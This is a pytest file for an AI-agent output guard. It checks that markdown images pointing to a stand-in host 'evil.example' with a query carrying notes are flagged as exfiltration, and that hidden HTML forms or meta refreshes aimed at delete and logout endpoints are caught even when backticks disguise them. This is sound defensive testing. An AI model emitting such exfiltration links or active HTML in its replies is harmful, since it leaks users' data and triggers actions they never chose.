"""Dec 26 review of the output validators: a URL or code span the guard ended before the client did."""

from __future__ import annotations

import pytest

from agentsec.middleware.validators import (
    Action,
    DangerousContentValidator,
    ExfilLinkValidator,
)
from tests.timing import cpu_budget

BOTH = pytest.mark.parametrize("renderer", ["commonmark", "python-markdown"])
EVIL = "evil.example/p?q=notes"
IMG = f"![x](https://{EVIL})"


def images(text: str, renderer: str) -> bool:
    links_warn = ExfilLinkValidator(
        ["ok.com"], links_action=Action.WARN, markdown_renderer=renderer
    )
    return any("image" in v.message for v in links_warn.check(text))


def active(text: str, renderer: str) -> bool:
    return bool(DangerousContentValidator(markdown_renderer=renderer).check(text))


# --- a bare URL takes the backtick after it (GFM autolinks) ---------------------------------------


@BOTH
@pytest.mark.parametrize(
    "url",
    [
        "https://ok.com/a",
        "HTTPS://ok.com/a",
        "www.ok.com/a",
        "(www.ok.com/a",
        "**www.ok.com/a",
        "https://ok.com/a\u00a0b",  # GFM ends a URL at ASCII whitespace only
        "`code` https://ok.com/a",
        "https://ok.com/" + "a" * 5000,
    ],
)
def test_a_backtick_in_a_bare_url_opens_no_code_span(url: str, renderer: str) -> None:
    assert images(f"See {url}` {IMG} `", renderer)
    assert images(f"See {url}` ![r] `\n\n[r]: https://{EVIL}", renderer)
    assert active(f"{url}` <form action=/del><button>Go</button></form> `", renderer)
    assert active(f"{url}` <meta http-equiv=refresh content='0;url=/logout'> `", renderer)


@BOTH
@pytest.mark.parametrize(
    "prose",
    [
        "Run `curl https://ok.com/a` then use `<form>`",
        "`https://ok.com/a`,`<form>`",
        "https://ok.com/a `<form>`",
        "see https://ok.com/a\n`<form>`",
    ],
)
def test_a_code_span_next_to_a_url_stays_code(prose: str, renderer: str) -> None:
    assert not active(prose, renderer)
    assert not images(prose.replace("<form>", IMG), renderer)


def test_the_bare_url_scan_is_linear() -> None:
    guard = DangerousContentValidator()
    for text in ("https://a`" * 20_000, "://" * 30_000 + "a`" * 50_000):
        with cpu_budget(5, repr(text[:10])):
            guard.check(text)
